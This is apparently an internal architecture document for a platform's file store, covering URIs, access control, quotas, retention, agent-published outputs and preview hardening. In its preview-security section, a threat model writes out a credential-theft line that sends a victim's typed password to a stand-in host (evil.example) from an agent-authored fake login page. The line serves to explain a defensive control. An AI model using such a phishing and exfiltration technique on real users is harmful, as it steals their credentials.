# Files Platform

The durable, first-class file store: user uploads that runs consume and deliverables that agents publish, addressed by a stable opaque `appfile://` URI, with access inherited from the container (run or chat session). Bidirectional — bytes flow **into** runs (user attachments) and **out of** runs (agent outputs) — and chainable: an `appfile://` produced by run A can be fed into run B.

Core code: `apps/api/src/services/files.ts` (service), `apps/api/src/routes/files.ts` (routes + preview), `apps/api/src/services/file-preview.ts` (preview tokens + CSP), `packages/db/src/schema/files.ts` (schema).

## Model

One unified table (`files`) holds both origins, discriminated by `purpose`:

| `purpose`      | Origin                                                                     | Container                     | Downloadable by                   |
| -------------- | -------------------------------------------------------------------------- | ----------------------------- | --------------------------------- |
| `user_upload`  | A staged upload materialized on first consumption by a run or chat session | `run_id` or `chat_session_id` | its creator only                  |
| `agent_output` | A deliverable an agent published from a run                                | `run_id`                      | anyone who can read the container |

Key facts:

- **`capabilities.download` is derived, never stored** (`getFileCapabilities`): an `agent_output` is downloadable by anyone who can read the container; a `user_upload` only by its own creator — so an upload is never re-served to other actors via the API (kills the CDN-abuse vector). The `/content` route enforces it; `toFileDto` surfaces it.
- **`sha256`** is computed streaming at write (`createHashingCounter`, optionally with mid-stream byte caps, `Bun.CryptoHasher`) for integrity + agent-output dedup.
- **Attribution** (`user_id` / `end_user_id`, `package_id`) is copied from the container at creation.
- **Casing**: SQL snake_case, Drizzle TS camelCase, wire snake_case **except** the universal DB-convention carve-outs (CASING_CONVENTIONS.md 4b), which stay camelCase on the wire: `id`, `spaceId`, `runId`, `packageId`, `createdAt`, `expiresAt` (also the `?runId=` / `?packageId=` list filters). `chat_session_id` is **not** on that list — it stays a snake_case domain field. See `docs/CASING_CONVENTIONS.md`.

## URI scheme

`appfile://file_<uuid>` — opaque, **stable for the file's lifetime, never re-minted** (D6). This is the claim-check the whole platform passes around: a launch resolves it (`request-files.ts`), chat messages store only it (never the ephemeral `upload://`), and MCP exposes it as a `resource_link`. `parseFileUri` validates the `file_` + ≥8-char id shape (`FILE_ID_RE`) before any DB hit.

**Why `appfile://` and not `file://`.** `file://` is already taken: it means the local filesystem, and MCP uses it for local resources. An opaque platform id under that scheme is ambiguous to the model and to every MCP client — one handed `file://file_x` has every reason to try opening it on disk. The platform claims its own scheme instead.

**`appfile://` is the only spelling written AND the only one read.** A `document://` value fails at `parseFileUri` (400), and `FILE_ID_RE` accepts only `file_` ids.

The row id prefix is `file_`, minted by `prefixedId("file")` and pinned once in `FILE_ID_RE` (`packages/core/src/file-uri.ts`), which every validator and URI parser reads. An id of another shape is unaddressable.

Contrast with the ephemeral `upload://upl_x` staging handle: uploads have a short TTL (`UPLOAD_RETENTION_HOURS`) and exist only for the PUT-then-consume window; once consumed, the durable `appfile://` takes over (so `rerun_from` re-resolves `appfile://`, not bound to the upload retention window).

## Storage layout

A row's `storage_key` is `<bucket>/<path>`, and `parseStorageKey` (`services/files.ts`) splits it back at read time — one parser for every consumer (download, delete, orphan sweep). Two buckets:

| Bucket    | Holds                                                            | Lifetime                                         |
| --------- | ---------------------------------------------------------------- | ------------------------------------------------ |
| `files`   | every durable file's bytes (`FILES_BUCKET`, `services/files.ts`) | until the row is deleted and its purge job runs  |
| `uploads` | staged, not-yet-consumed upload bytes (`UPLOAD_BUCKET`)          | `UPLOAD_RETENTION_HOURS`, then the staging sweep |

`FILES_BUCKET === "files"` and every `files.storage_key` is written `files/<space>/<id>/<name>`; `orphanScanBuckets()` (`services/storage-orphans.ts`) reconciles the two. A bucket literal that disagrees with the stored keys points every download, deletion and orphan sweep at a bucket that holds nothing, with no error until a download 404s on a file that is physically there.

Run workspaces live outside both buckets, under `run-workspace/<run>/files/*` plus a manifest the teardown worker expands (see "No silent storage orphans"). `runWorkspaceFileKey` (`services/run-workspace-manifest.ts`) is the single builder for that key, and the deletion index resolves teardown keys through it.

## ACL — inherited from the container (D2, D7)

No per-file grants. `resolveFileAcrossSpaces` derives access at check time:

- **`run_id` container** → the run's read semantics: org+space scope match, plus the end-user guard (`row.endUserId !== actor.id → notFound` for an end-user actor), mirroring `routes/runs.ts`.
- **`chat_session_id` container** → chat sessions are per dashboard user; only the owner reads.
- **A conversation's files** (`?context_chat_session_id=`, `chatContextFileFilter`) → its attachments, plus what its runs (`conversationRunIds`, `RUN_TREES.md` "Reading a tree") produced or consumed, in the listed spaces. Another member's conversation lists nothing.
- A cross-org, cross-space, or cross-actor id is **indistinguishable from a missing one** (returns null → 404).

  A door taking a file by id calls `resolveFileAcrossSpaces` / `resolveFilesAcrossSpaces` (`services/files.ts`), which enters the FILE's own space under the caller's grant there (`FileAccess.grants`, which must hold `files:read` for a read), then this ACL. The one widening is `FileAccess.conversationId`: an upload the issuing chat conversation holds in the actor's own personal space resolves through its container (the session owner), under `files:read` alone.

  A request builds its `FileAccess` with `requestFileAccess` (`lib/file-access.ts`): the space it entered under its own set, every other space it reaches (`callerReachableSpaces`: none for a credential bound to a set of spaces, which acts in the space it entered), and the conversation when the ceiling admits `files:read` outside a role preview. A read asks `files:read` in the file's space; `DELETE` and `POST …/keep` ask none (`door: "lifecycle"`) and act on the file so resolved under their own capability, `files:delete` in its space or its creator under the ceiling.

  Its callers are run inputs, every REST door by id (`GET /api/files/{id}` and `/content`, so the `content_url` an oversized MCP read returns works under the same authorization, then `DELETE` and `POST …/keep`), the `runId` filter of the lists (a run's inputs live outside the listed spaces) and the MCP module's file readers (`read`, `resources/read`, `validate_package_file` / `import_package_file`). Chat attachments pass the turn's spaces, and the conversation only while the turn reaches the caller's personal space.

**Cross-actor references honour `capabilities.download` (a `user_upload` is creator-only content).** Because a run is org-wide-visible to members, container resolution alone would let member B reference member A's private upload. So both surfaces that hand a file to a _different_ actor's context gate on it, not just container ACL:

- **`appfile://` run input** (`request-files.ts`): resolved in the file's own space by `resolveFilesAcrossSpaces` (one batch for every ref), under `requestFileAccess`: the request's own set when the file lives in the run's space, else the set its credential reaches there. `files:read` is required in both cases.

  A credential bound to one space — an API key, an end-user, a token whose audience is a space, a request on the space-pinned MCP endpoint (which pins its credential, dispatches included) — reaches no other, with no branch of its own; a session, an MCP instance token and a dashboard OAuth delegate with an organization audience reach every space they hold a role in, and a credential bound to a set of spaces (a message's bearer) reaches the one space the request entered, so its `start_run` launched in B refuses a team file of A as missing, and `POST /api/runs/inline` and `invoke_operation runInline` answer alike.

  The issuing chat conversation (`issuingRun(c)?.message?.chatSessionId`: the one a message's bearer was opened for, no other strategy's) adds its own uploads in the caller's own personal space, never under a role preview, capped by the credential's ceiling (`ceilingAllows(c, "files:read")`): a limited conversation's bearer does not reach that space. It widens reads only: `DELETE` and `keep` of such an upload take the grants of its space alone (`door: "lifecycle"`), which a bearer entered elsewhere does not hold, so it answers 404.

  Then a `user_upload` whose creator is not the resolving run actor is **rejected as not-found** (404) — a member cannot deliver another member's upload into their own run. An `agent_output` stays freely referenceable by anyone who can read the run (the intended chaining case, D6).

  Each consumed file is audited once the run exists, attributed like `run.triggered` and in the same request (`file.consumed`, in the run's space, `after: { runId, fileSpaceId }`, once per file — `filesConsumedEvents` in `services/run-input-files.ts`). No product surface reads `audit_events`, so `fileSpaceId` (a personal space's id included) is seen by operators only. A run in space B that reads a file of space A or of a personal space publishes its outputs and journal to B's readers: giving the file is the explicit gesture.

- **`capabilities.preview` / `preview_kind` / `preview_url`** (`toFileDto`): `capabilities.preview` and a `preview_kind` (`html` | `image` | `pdf` | `text`, or null) ride every row (true / non-null for a readable file of a previewable kind — see "Preview kinds" below), but the signed `preview_url` is minted **only** on the single-file `GET /api/files/{id}` — list rows carry the first two and no token (a gallery page must not sign a short-lived token per row; the file's page (the reader) refetches the single GET for a fresh token on open).

  All three are gated on `capabilities.download`, so a member never receives a working preview link (nor a non-null `preview_kind`) for another member's `user_upload`. The preview token additionally binds the minting actor, and the preview route re-checks it against a `user_upload`'s creator — a hand-crafted token that verifies is still refused (401).

`listFilesForActor` (the gallery) applies the same visibility: a member sees the run-contained files of the runs it may read (every run with `runs:read-all`, its own otherwise) plus chat-contained files only from their own sessions; an end-user sees only their own rows (`actorScopeFilter`). The files of a chat message are listed, read, kept and deleted by [its reader](CHAT.md#a-message-is-a-run) alone (`ofHiddenMessage`). Those sent with a message that a reader of its run may not read ([RBAC, §3.3](RBAC_PERMISSIONS_SPEC.md#33-space-roles)) are left out of their lists (`sentWithWithheldMessage`), with a `runId` too.

Keyset pagination on `(createdAt, id)` DESC, each page with the `total` of its filters. It takes one grant per space (`SpaceGrant`: the space and the caller's effective set there) and decides each row by its own space's: `GET /api/files` passes the request's space, `GET /api/orgs/{orgId}/files` one per space where the caller holds `files:read` (`docs/architecture/SPACES.md`, "Reading across spaces").

With a `runId` (one run, or up to 100, comma-separated, each judged on its own), a caller who does not read that run as its files' container (`readsRun`: its launcher, or `runs:read-all`, the run branch of a read by id; `runs:read` governs the run resources, not their files) is listed nothing of it, not its inputs, its launch uploads nor its outputs.

For a caller who may, the files the run consumed, those of its message included, are read by id in their own spaces, in one batch under the request's `FileAccess`: a team run's input from its launcher's personal space is listed for the launcher, and for nobody who does not reach that space. Each row's `keep` / `delete` follow `files:delete` in the row's own space under the same `FileAccess`, as a read by id decides them.

The cookie-less preview route uses `loadFileForPreview` (org-scoped only) — its signed token IS the authorization; for a `user_upload` the token's bound creator must match the file's, so no container re-check is needed while private uploads stay creator-only.

## Quotas, retention, GC (D3, D4)

All quotas are **synchronous at the write** (async quotas are a documented footgun):

- **`FILE_MAX_BYTES`** (default 100 MiB) — per-file cap → 413.
- **`ORG_STORAGE_QUOTA_BYTES`** (default unlimited) — per-org byte quota tracked transactionally on `organizations.files_bytes_used`, re-checked under `FOR UPDATE` inside the commit → 403 `storage_limit_exceeded`. The effective limit is `organizations.files_bytes_limit ?? ORG_STORAGE_QUOTA_BYTES ?? unlimited` (`effectiveOrgStorageLimit`). A metering module (`@appstrate/module-billing`) is the logical owner of the per-org override: it maps its own plan to a byte value and writes it through the `PlatformServices.setFileStorageLimit` capability (enforcement 100% core, pricing 100% module — zero-billing-vocab constraint). The env var stays the fallback when no override is set.
- **`RUN_MAX_OUTPUT_BYTES`** (default 256 MiB) — ceiling on total bytes a single run may publish, checked at commit under the organization's row lock → 413.

The S3 write completes **before** the DB commit, so any DB failure deletes the just-written object (`commitFileRow`) — bytes are never stranded uncounted.

**Counter drift & reconciliation.** The `files_bytes_used` counter is maintained transactionally on every `createFileFromUpload` / `createFileFromStream` / `deleteFile`, on detach-or-delete, and before the space/end-user cascades remove their file rows. Each of those paths locks the organization first, matching the write lock order, so a concurrent write cannot be omitted or double-counted. `reconcileOrgFileBytes()` (files.ts) still locks each organization row and recomputes from `SUM(files.size)` once per day as defense in depth for manual SQL or an unmediated FK cascade. Transactional maintenance is the correctness path; reconciliation is not required for normal quota accuracy.

**No silent storage orphans.** Every service-mediated row deletion records its storage key in `storage_deletion_jobs` in the same transaction. Organization/space teardown also records each run bundle and manifest; the worker reads the manifest, deletes every `run-workspace/<run>/files/*` object, and deletes the manifest last so a partial failure remains retryable. End-user deletion does **not** enqueue run-workspace jobs because runs survive with `end_user_id = NULL`. `scripts/storage-orphans.ts` uses the storage list capability as an operator backstop for unmediated file objects, not as the primary deletion mechanism.

**Retention**: default permanent (`expires_at` null). `FILE_RETENTION_DAYS` (default unset) stamps a default `expires_at` at creation (operator-set instance policy, GitLab pattern). `cleanupExpiredFiles` sweeps the partial index (`WHERE expires_at IS NOT NULL`) every 15 min (`fileGcJob`, started by `boot.ts`), batch-deleting rows, decrementing each org counter, and atomically enqueuing the corresponding object purges.

## Lifecycle & chaining (D8)

An `appfile://` is **durable and chainable**: an `agent_output` from run A can be fed into run B as input, and must outlive A's deletion. Two pieces of machinery deliver that promise — a consumption ledger and a detach-or-delete teardown — so the two user-driven container deletions leave **no orphan storage objects and no counter drift**.

**Consumption ledger (`file_links`).** Every `appfile://` a run is given, in a field, with its [message](./AGENT_MESSAGE.md) or for its context (`context_files` of an inline run), writes a `(file_id, consumer_run_id)` link — the record of "which _other_ runs still need this file".

Run creation locks and revalidates every referenced file in the org (an input may live in another space than its run), then inserts the run and its links in **one transaction**. Either all inputs are protected or no run is created (`409 file_unavailable`); there is no resolve/create deletion window. Duplicate ids are deduplicated and link inserts remain idempotent (`onConflictDoNothing`).

**Only a consumer in the file's own space protects it** (`protectingLink`, `services/files.ts`): a run of another space borrowed the file and keeps no claim on it, so an explicit delete, the retention sweep and a container teardown (a conversation deleting its personal upload) remove it, and that run's rerun answers `404` on the missing input. A run never links to its own outputs (the consumer run is brand-new, so it is never an input file's own container).

**Detach-or-delete teardown.** The two user-driven container deletions — `DELETE /agents/:pkg/runs` (`deletePackageRuns`) and `DELETE /api/orgs/:orgId/chat/sessions/:id` (`services/chat-messages/delete.ts`) — do not let the FK cascade blindly drop contained files. `detachOrDeleteContainedFiles` runs **before** the container delete and decides per contained file:

- **Protected → detach.** A file a live consumer outside the deleted set still needs (run variant: a `file_links` row whose `consumer_run_id` is not in the deleted run set; chat variant: _any_ link at all — a chat session is never itself a consumer; in both, a consumer of the file's own space) is **detached**: its container is NULLed, but id, bytes, counter, and storage object are untouched. A rerun of the surviving consumer still resolves the same `appfile://` URI.
- **Unprotected → delete.** Nothing else references it: the row is deleted, the org byte counter decremented, and a durable storage-deletion job enqueued in one transaction.

Erasing what a former member left (`eraseAssistant`) also deletes a file already detached when the runs it erases were its last protecting consumers.

Explicit `DELETE /api/files/:id` uses the same row lock and refuses a file linked by a consumer of its own space with `409 file_in_use`. Retention GC likewise skips expired files so linked; once their consumer links disappear, a later sweep can reclaim them.

Because the delete branch decrements the counter and durably queues the object purge, these two paths produce **no orphan objects and no counter drift**. The teardown runs in its own transaction, separate from the container delete: a crash between the two is idempotent (a re-attempt finds the files already handled and finishes the runs/session delete).

**Detached ACL.** A detached file (both containers NULL — the legal state under `chk_files_single_container`) has no container to inherit an ACL from, so the **row's own attribution** answers the question its container used to: a published file copies its run's attribution (`lib/run-visibility.ts`), and the teardown NULLs only the container, never the actor columns. Detaching therefore neither widens nor narrows a row:

- a detached **`user_upload` is creator-only in full** — metadata included, and not opened by any grant: a non-creator is refused at `resolveFileAcrossSpaces` (resolves to null → 404) and the row is excluded from other members' lists. Deletion never widens a private upload.
- a detached **`agent_output` stays exactly as readable as it was inside its run** — its producer, or a `runs:read-all` holder. That is the chaining case: run B, launched by the member who produced run A (or by a supervisor who could read run A), still reads and re-consumes A's now-detached output; a member who could not read run A does not gain it by A being deleted.

**Scope boundary.** Only **run-input consumption** is protected — that is the sole relationship the ledger tracks. A chat message that merely _references_ a deleted run's file is not a consumer; once that run (and its file) is gone the reference degrades to a clean **404**, the same as a link to a deleted run. Tenant teardown (org / space / end-user delete) deliberately does not detach linked files: its finality wins over chaining. It still locks the parent before enumeration, accounts bytes synchronously, and enqueues every owned object before the FK cascade. End-user teardown is the exception for runs themselves: runs survive via `ON DELETE SET NULL`, so their workspaces are preserved.

### Between two turns

A run that continues another (`previous_response_id`, `RUN_TREES.md` "Continuing a run") is given back the files of every turn of its conversation: those a turn was given as input and those its own run published, not what its child runs published. `giveBackFiles` (`services/conversation-files.ts`), called by `resolveRequestFiles` for every door, decides it at launch:

- **What a turn had is read from rows and links, never from text.** An input counts when the turn contains it (its upload) or is linked to it; an `appfile://` a message merely writes is not a file of the turn. A link that nothing the turn was given names (`givenFileValues`: its input, its message, its `context_files`) is a file it was itself given back: its origin is an earlier turn of the same chain.
- **Access is judged for the caller of the new turn**, by the function its own `appfile://` inputs go through (`RunInputCaller.resolveFiles`, then `capabilities.download`), so continuing a run gives access to nothing more. The whole chain is read each time: a file refused to the caller of turn 2 can be given to the caller of turn 3.
- **Places.** An input returns to the workspace name it had; a published file goes beside the inputs, under `files/`, since `outputs/` would publish it again. Each turn's names are assigned from that turn alone (`assignWorkspaceNames`), so another turn's file moves none. For one place the most recent file wins, a publication over an input of the same turn, and this turn's own inputs over everything earlier. That is decided before access: a refused or deleted file is not replaced by an older version.
- **Caps** (`RUN_MAX_FILES`, `WORKSPACE_MAX_FILES_BYTES`) apply to the turn as a whole: its own inputs first, then the most recent files that fit.
- **What is left out is named in the new message, with a reason, and never fails the launch**: deleted or purged, sent inline (its bytes are not kept), refused, or over a cap. The name of a deleted upload comes from the `## Files` list of its turn's message, that of a deleted publication from its `file_published` step.
- **A file given back is linked to the run** (`givenBackFileIds` of `createRun`), so the ledger protects it as an input's; one deleted between the copy and the insert is only left unlinked. The run does not present it as an input: its page, its `runId` file list and `file_counts` read what the run was given (`givenFileIds`: `runs.input`, `runs.message` and `runs.context_files`), where it is not. A chat's file list (`context_chat_session_id`) reads the links, so it holds the file, as one its runs used. Its audit is `file.consumed` with `givenBack: true`.

## Native primitive vs import/export integrations (D9)

**Decision.** `appfile://` is a **native platform primitive** — the canonical store lives in the `files` table, addressed by the platform's own opaque URI. External repositories (Google Drive, S3, Dropbox, …) are **import/export integrations**, never the canonical store.

**Why the canonical store cannot be an external repository.** The three guarantees the rest of this document relies on are all things only a first-party store can provide:

1. **Container-inherited ACL evaluated at platform check time** (D2/D7). Access is derived from the run/chat container at read time, in the platform's own authorization context. A foreign repository has its own ACL model the platform neither owns nor can evaluate per request against the run/chat container.
2. **Synchronous quota enforcement at the write** (D3). `ORG_STORAGE_QUOTA_BYTES` is re-checked under `FOR UPDATE` inside the write transaction (403 before the bytes land). An external repository enforces its own limits asynchronously, if at all — the platform cannot make a byte-exact admission decision at write time against a store it does not transact with.
3. **Lifelong opaque URI stability + the lifecycle guarantees above** (D6/D8). The `appfile://` id is stable for life and never re-minted; detach-or-delete keeps a chained file resolvable across its producer's deletion. External links are mutable, can expire, and can be re-minted or revoked out from under the platform.

An external repository can guarantee none of the three. Integrations therefore stay the right home for the two directions that _do_ cross the boundary: **import** (pull external bytes in → materialize them as an `appfile://`) and **export** (push a published file out to a repository). The canonical copy — its ACL, its quota, its lifecycle — stays on the platform.

## Inbound flow — upload → file

1. `POST /api/uploads` stages an upload; `PUT` streams the bytes into the ephemeral `uploads` bucket.
2. On consumption (`upload://` in a run input, or a chat attachment — staged in the caller's personal space, the only space `resolveChatAttachment` takes an upload from), `createFileFromUpload` streams the `uploads` bucket → the durable file bucket (`files`) (hashing on the fly, reusing `consumeUploadStream` for size + magic-byte MIME validation), inserts the row, and increments the quota — transactionally.
3. The persisted run input is rewritten `upload://upl_x` → `appfile://file_y` (durable source of truth). `materializeRunUploads` runs after the run row exists; a failure rolls back the batch and `prepareAndExecuteRun` ends the run `failed`.

## Outbound flow — agent → file

Every publish happens in the platform process, by the loop that hosts the run: the text of a `publish_file` call, or a file read through the workspace port of a run whose sandbox gives it a workspace, stored with `storeRunFile` (`services/run-files-publish.ts`, called by `services/run-loop/run-file-publisher.ts`). No HTTP route publishes a run's file. The run must be `running` (`assertRunPublishes`, `409 run_not_running`), and the row takes its creator, end user and package from the run row.

- **Store** (`createFileFromStream`): the per-file cap is enforced mid-stream (`createHashingCounter`), the per-run byte and count caps and the org quota at commit under the organization's row lock, and an identical `(run, sha256, name)` returns the existing row. That dedup has two layers: a SELECT before the commit, and a partial **unique index** `(run_id, sha256, name) WHERE purpose = 'agent_output'` whose violation resolves to the winner's row. The stored type is the declared one corrected from the bytes (`resolveAgentOutputMime`): a recognised type that contradicts it wins, and `application/octet-stream` over UTF-8 text is stored as `text/plain`. A new file emits a **`file.published`** audit event attributed to the run's actor; a deduplicated one is silent.
- **`publish_file` harness tool**: registered by `PiRunner` when its host supplies a `fileUploader` (every platform run), never declared in the manifest. It takes exactly one source: `content` + `name`, UTF-8 text the model wrote (at most 1 MiB, counted in UTF-8 bytes, the media type declared from the name), on every run; or a workspace `path`, declared only when the run has a workspace. It records a **`file_published`** step in the run's transcript (`filePublishedStep`, `@appstrate/runner-pi`). Publishing a name again with other bytes adds a file. Which file a run features is derived from what it produced, not declared by the model.
- **`outputs/` sweep** (`sweepOutputs`, `@appstrate/runner-pi`): at the end of a run with a workspace, before its terminal status, the platform publishes every file of `outputs/` not published yet, within two minutes and 3 files at a time. An unchanged file already published under a custom display name is not republished under its basename; distinct files with identical bytes stay distinct. A file that fails is not retried: it is logged, counted in the artifacts summary, and never blocks finalize.

  A workspace shared by runs of one tree is swept once, at the end of the run that owns it and in its name, after the others ended; what one of them published and left unchanged is not published again (`SharedSandbox.published`; `docs/architecture/RUN_TREES.md`, "Shared sandbox").
  - **Hidden files are excluded**: any entry whose relative path has a segment starting with `.` (`.env`, `.netrc`, everything under `.git/`). `publish_file` is unaffected: see "Hidden-file policy" under Hardening.

The `file_published` step is stored in `transcript_entries` and reaches whoever follows the run's transcript (`GET /api/realtime/transcript`): the run page's Journal draws it as a step. The chat's run block lists the files a run produced once it ends, from the run's files (the `runId` filter of the organization's list, several runs at a time), never from its steps.

**On the run page, which file is featured is derived client-side from the count of what the run PRODUCED** (`featuredRunFile`, `apps/web/src/lib/files.ts`): 0 produced files feature nothing, exactly 1 is shown in its viewer at the top of Résultats › Productions, several are listed for the user to pick. Only `purpose = 'agent_output'` rows belonging to this run count — an input it merely consumed never makes a run single-file.

**The chat features nothing:** its run block lists every produced file and opens one only when the user clicks it, whatever the count. There is no server field, column or index behind any of it. A deleted or expired file simply stops being counted, and there is no second pointer to repair.

## Run report

An agent's user-facing report is **a file**. The convention, one rule in every prompt (`## Deliverables`): a file the agent writes itself is published with `publish_file({ content, name })`, under a concise, task-specific name that remains understandable outside the run (for example, `analyse-concurrents-restaurants-lyon.md`); in a run with a workspace, a file produced by code, or one built over several passes, goes under `outputs/` for the finalize sweep (or is published by `path` after its final edit). Nothing about presentation is asked of the agent: the rule is derived from the count (above).

Context-free names such as `report.md`, `summary.md`, `output.md`, `result.md`, `document.md` and `file.md` are explicitly discouraged in the platform prompt. The finalize `outputs/` sweep auto-publishes every other deliverable, and it feeds the same count — a second published file is precisely what turns a featured single file into a plain list.

- **Consultation path**: when the run produced exactly one file, the run page opens it in **Résultats › Productions**. When it produced several, that section lists them by their descriptive filenames. Markdown renders inline client-side and sanitized (see "Preview kinds", 1 MiB inline cap); the cookie-less server preview route still serves markdown as inert `text/plain` (the rich render is a viewer-side `<Markdown>` render, never the iframe).

## Run page panes

The run-detail page is the run's Journal, with a side panel of three FIXED tabs (`RUN_PANEL_TABS` in `apps/web/src/lib/run-panel.ts`). Every one renders for every run, so no deep link can land on a pane that is not there:

| Tab        | Answers                                                                                                                                       |
| ---------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| `overview` | How the run went and was set up — problem, agent, version, trigger, runner, timing, activity and result counts, usage, input (its files too). |
| `results`  | What the run produced — its files (featured per the derived rule), the `output` tool's value, the memory it wrote.                            |
| `trace`    | Everything the run did, line by line, searchable and filterable (`?traceFilter=tools\|warnings\|errors`), one line at an address (`?entry=`). |

Tab keys above are the URL hashes; in the French UI the panes read « Vue d’ensemble », « Résultats » and « Trace », and the sections of Résultats « Productions », « Sortie structurée » and « Mémoire » (each shown only when the run has something there).

A hash that names a tab opens the panel on it. Without one the panel is open or closed as the reader last left it, closed on a phone, and shows `overview`, whose counts link into the other two. A file of the Journal opens as a page of the panel.

`results` and `overview` read the run's whole file container in one page: `results` keeps the files the run produced (`producedRunFiles`), the input section of `overview` the ones it consumed — uploads and files chained in from earlier runs (`runFileDirection`).

## HTTP surface

| Method + path                 | Guard                                                    | Purpose                                                        |
| ----------------------------- | -------------------------------------------------------- | -------------------------------------------------------------- |
| `GET /api/files`              | `files:read` + actor filter                              | Gallery listing, keyset-paginated                              |
| `GET /api/files/{id}`         | `files:read` in the file's space + container ACL         | Metadata DTO; the only surface that mints `preview_url`        |
| `GET /api/files/{id}/content` | `files:read` in the file's space + `download` capability | 307 → presigned GET, or proxy-stream                           |
| `DELETE /api/files/{id}`      | read by id, then `capabilities.delete` in its space      | Delete; 409 `file_in_use` while a run of its space consumes it |
| `POST /api/files/{id}/keep`   | read by id, then `capabilities.keep` in its space        | Clear `expires_at`                                             |
| `GET /preview/files/{id}?t=…` | signed token only, no auth pipeline                      | Hardened preview bytes — contract below                        |
| `GET /api/orgs/{orgId}/files` | `files:read` per space                                   | The same listing across spaces; `…/{id}` reads one file        |

A run's input files are placed in its workspace by the loop, and its outputs published by it, both in process: no route serves either.

## Preview security (D5)

Previewable files are served **only** from a hardened, cookie-less route, `GET /preview/files/:id` — mounted **outside `/api`, before the auth pipeline**, so no cookie/API-key/org middleware ever touches it. Shared layers (every kind):

- **Token-only auth**: a short-lived signed token in the URL (`?t=`, `PREVIEW_TOKEN_TTL_SECONDS` = 300), minted by `GET /api/files/:id` (`mintPreviewUrl`), verified constant-time, bound to one file id. No session is read; a request without a token is 401. Never sets a cookie.
- **Hardening headers**: `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, `Cache-Control: private, no-store`, COOP `same-origin`, CORP tuned to same-origin vs cross-origin serving.
- **10 MiB cap** (`PREVIEW_MAX_BYTES`) and the **S1 creator gate** (a `user_upload` preview is refused unless the token's bound minting actor matches the file's creator) apply to all kinds.
- **Active HTML requires a nested frame — in every mode.** The route serves `html` as **active HTML only for a proven nested-document load** (`Sec-Fetch-Dest: iframe`, a browser-set header script cannot forge); every other context — top-level navigation, `fetch`, `object`/`embed`, and a **missing** header (non-browser client, or a browser too old to send it) — is served as inert `text/plain; charset=utf-8` source with `default-src 'none'`. Fail-closed, `Vary: Sec-Fetch-Dest`, and **no separate-origin exemption**.

  Why a top-level render is refused rather than hardened: the CSP blocks exfiltration (`connect-src`, `form-action`, `img-src`, `base-uri`) and its `sandbox allow-scripts` revokes the file's origin, but a sandboxed navigable may **always navigate itself** — measured in Chrome against that exact header, a top-level `location = …`, `<meta http-equiv="refresh">` and a plain `<a href>` click all succeed.

  The attack that survives is not "reach the app's session": the agent-authored file **is** the fake login page, rendered top-level on a hostname the user trusts, and what the victim types leaves **by navigation** (`location = "https://evil.example/?p=" + password`) — a channel no CSP directive covers. Refusing the render is the only control over it. Degrading rather than erroring keeps a shared link readable: the token holder sees the markup as source, which it could download anyway, but nothing renders.

  The decision lives in one function, `mayServeActiveHtml(secFetchDest)` (`services/file-preview.ts`) — its only input is the loading context.

- **Product consequence**: two degradations, and the second is easy to miss.
  - **Top-level**: a `preview_url` opened in its own tab shows the file's **source**, not the rendered page — in every mode. That is why "open in new tab" opens the SPA's reader page (`/o/:org/s/:space/files/:fileId`, `:space` a space id or `all`, `apps/web/src/pages/file-reader.tsx`) instead: the platform's page frames the same sandboxed iframe, so the HTML renders and `frame-src` still bounds its navigations. The reader link, not `preview_url` (whose token expires after `PREVIEW_TOKEN_TTL_SECONDS`), is the one to share: its address names the file's organization and a space (the file's own, or `all`, where the API finds the space that holds it), so it opens for any member allowed to read the file.
  - **Inside the SPA's iframe**: a UA that does not send `Sec-Fetch-Dest` at all (Safari < 16.4) gets the same inert source **in the SPA's iframe too**, `USERCONTENT_URL` or not.
- **Separate origin (optional)**: `USERCONTENT_URL` points a second registrable domain (eTLD+1) at the same server → the browser gives the preview its own cookie jar, storage partition, and process (site isolation). When set, `preview_url` is minted on that origin. It does **not** unlock a top-level active render (above); its value is defence in depth for the render that does happen.

  Note what that value is **not**: a proxy stripping the CSP header does not put agent script on the app's host with the SPA's storage and cookies, because the only context that renders active HTML is the SPA's `<iframe sandbox="allow-scripts">` and that **attribute** survives header stripping — the document stays opaque-origin either way.

  The residuals a separate host is genuinely the last layer against are (a) a UA that ignores sandboxing altogether, which ignores the attribute exactly as it ignores the header; (b) a **future app-origin embedder that frames the preview without the attribute** — `frame-ancestors <appOrigin>` deliberately permits any app-origin page to frame it, so for such an embedder the response header is the only control; and (c) the ordinary partition — its own cookie jar, storage and process. The hosted deployment always sets it.

  Because none of that is verifiable at runtime, the env schema refuses to boot when `USERCONTENT_URL` shares `APP_URL`'s **host** (identical value, or the same host on another port/scheme — cookies are host-scoped, not origin-scoped), and requires `https://` in production. A different registrable domain is stronger than a different host but is not machine-checked (correct eTLD+1 detection needs the Public Suffix List), so it stays the documented recommendation while a different host is the enforced floor. Setting it also changes the **SPA document's** CSP: `frame-src` names this origin instead of `'self'`, so the two move together automatically (`buildSpaCsp()`) — there is no second place to update.

### Preview kinds

A file's mime is classified by `previewKind()` (`@appstrate/core/mime`: one source of truth for `preview_kind`, `capabilities.preview`, the route's serving branch, and `localPreviewKind()`, the `image`/`pdf`/`text` subset the chat composer previews from the browser's own `blob:` copy of a file not yet sent — the SPA's `frame-src` allows `blob:` for the pdf frame; `html` needs the preview origin):

| `preview_kind` | Mimes                                                         | Served as                                                                                                                                                     | Frontend render                                                     |
| -------------- | ------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------- |
| `html`         | `text/html`                                                   | Buffered, `<meta>` CSP injected, strict CSP header (`script-src`/`style-src 'unsafe-inline'`, `sandbox allow-scripts`), full `Permissions-Policy`             | `sandbox="allow-scripts"` iframe                                    |
| `image`        | `image/png`, `image/jpeg`, `image/gif`, `image/webp`          | Streamed, stored mime, `inline`, `default-src 'none'` CSP                                                                                                     | `<img>`                                                             |
| `pdf`          | `application/pdf`                                             | Streamed, stored mime, `inline`, `default-src 'none'` CSP                                                                                                     | **sandboxless** `<iframe>` (native viewer)                          |
| `text`         | `text/plain`, `text/markdown`, `text/csv`, `application/json` | Streamed, **always relabelled `text/plain; charset=utf-8`**, `inline`, `default-src 'none'` CSP (client-side `fetch()` allowed by the global CORS middleware) | `fetch()` → `<pre>`; **markdown → sanitized rich render** (≤ 1 MiB) |
| (null)         | everything else                                               | 404 (indistinguishable from not-found)                                                                                                                        | download only                                                       |

